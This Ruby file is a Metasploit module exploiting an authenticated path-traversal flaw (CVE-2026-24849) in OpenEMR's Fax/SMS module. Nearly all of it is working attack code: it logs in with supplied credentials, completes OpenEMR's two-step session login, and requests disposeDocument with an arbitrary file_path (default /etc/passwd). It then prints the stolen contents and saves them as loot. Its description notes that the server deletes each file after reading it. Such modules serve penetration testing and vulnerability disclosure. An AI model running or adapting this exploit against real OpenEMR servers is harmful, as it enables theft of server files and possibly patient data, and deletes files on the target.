##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 7.0.4 Authenticated Arbitrary File Read',
        'Description' => %q{
          Authenticated arbitrary file read (path traversal, CWE-22) in the Fax/SMS
          (EtherFax) module of OpenEMR prior to 7.0.4 (CVE-2026-24849).
          EtherFaxActions::disposeDoc() takes the caller-supplied 'file_path' request
          parameter, checks file_exists(), and passes it straight to readfile() with no
          path canonicalization, allow-listing, or authorization check beyond holding a
          valid session. Any authenticated user can read arbitrary server-side files as
          the web-server user. Note that disposeDoc() unlinks the file after reading, so
          target root-owned files whose parent directory is not web-writable.
        },
        'Author' => [
          'doany1', # original PoC author (GitHub: doany1/CVE-2026-24849)
          'Rezwanul Haque', # module author
          'AMENDER' # module author
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24849']
        ],
        'DisclosureDate' => '2026-01-15',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR installation', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'OpenEMR password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('TARGETFILE', [true, 'Absolute path of the server-side file to read', '/etc/passwd'])
      ]
    )
  end

  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return nil unless res

    res.get_cookies
  end

  def do_login(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from the login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/ || location =~ /error=1/ ||
       body =~ /login_screen\.php/ || body =~ /error=1/
      print_error('Authentication failed (bad credentials or site)')
      return nil
    end

    # session id typically rotates on successful login
    fresh = res.get_cookies
    cookies = fresh unless fresh.nil? || fresh.empty?

    # Two-phase login (OpenEMR 7.0.3+): the session is not authenticated until the
    # main.php?token_main=... redirect target is fetched.
    unless location.include?('token_main')
      print_error('Login did not return a token_main redirect; cannot finalize session')
      return nil
    end

    final = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main.php'),
      'cookie' => cookies,
      'vars_get' => parse_query(location)
    )

    if final
      fresh = final.get_cookies
      cookies = fresh unless fresh.nil? || fresh.empty?
    end

    cookies
  end

  def parse_query(location)
    vars = {}
    query = location.to_s.split('?', 2)[1]
    return vars if query.nil?

    query.split('&').each do |pair|
      k, v = pair.split('=', 2)
      vars[k] = v.to_s
    end
    vars
  end

  def run
    cookies = seed_session
    if cookies.nil?
      print_error('Failed to seed a PHP session (login_screen.php unreachable)')
      return
    end

    cookies = do_login(cookies)
    return if cookies.nil?

    print_status("Authenticated as #{datastore['USERNAME']}; requesting #{datastore['TARGETFILE']}")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(
        target_uri.path,
        'interface', 'modules', 'custom_modules', 'oe-module-faxsms', 'index.php'
      ),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'type' => 'fax',
        '_ACTION_COMMAND' => 'disposeDocument',
        'file_path' => datastore['TARGETFILE'],
        'action' => 'download'
      }
    )

    unless res
      print_error('No response from the file-read request')
      return
    end

    body = res.body.to_s

    fail_markers = [
      'login_screen.php?error=1',
      'login_screen.php',
      'Problem with download',
      'Site ID is missing',
      'session timeout',
      'Session timed out'
    ]

    matched_fail = fail_markers.find { |m| body.include?(m) }
    if matched_fail
      print_error("Exploit failed (response contained: #{matched_fail})")
      return
    end

    unless body.include?('root:x:0:0')
      print_error('Response did not contain the expected file contents; target may be patched or module/provider not enabled')
      return
    end

    print_good("Arbitrary file read confirmed for #{datastore['TARGETFILE']}")
    print_line(body)

    path = store_loot(
      'openemr.file',
      'application/octet-stream',
      datastore['RHOST'],
      body,
      datastore['TARGETFILE'],
      'OpenEMR CVE-2026-24849 arbitrary file read'
    )
    print_good("File contents stored in: #{path}")
  end
end
